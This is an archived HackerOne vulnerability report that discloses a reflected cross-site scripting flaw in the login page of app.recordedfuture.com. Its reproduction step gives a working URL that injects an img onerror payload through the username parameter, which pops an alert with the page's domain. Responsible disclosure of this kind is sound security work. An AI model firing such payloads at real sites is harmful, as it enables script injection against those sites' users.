---
title: "[https://app.recordedfuture.com] - Reflected XSS via username parameter"
type: raw-vuln-report
source: hackerone
program: recorded-future
platform_id: "1201134"
url: https://hackerone.com/reports/1201134
severity: medium
state: closed
published: 2022-01-21
submitted: 2021-05-18
fetched_at: 2026-11-04
immutable: true
---

# [https://app.recordedfuture.com] - Reflected XSS via username parameter 

## Report Details
- **Report ID**: 1201134
- **URL**: https://hackerone.com/reports/1201134
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-05-18T15:27:09.503Z
- **Disclosed**: 2022-01-21T13:51:14.499Z

## Reporter
- **Username**: bombon
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: recorded-future

## Vulnerability Information
## Steps To Reproduce:

```
1-> Visit https://app.recordedfuture.com/live/login/?reset=x&username=xss%22%3E%3Cimg+src=x+onerror=alert(document.domain)%3E
```

## Impact

An attacker could be able to Inject Malicious Javascript to compromise users

## Attachments
No attachments
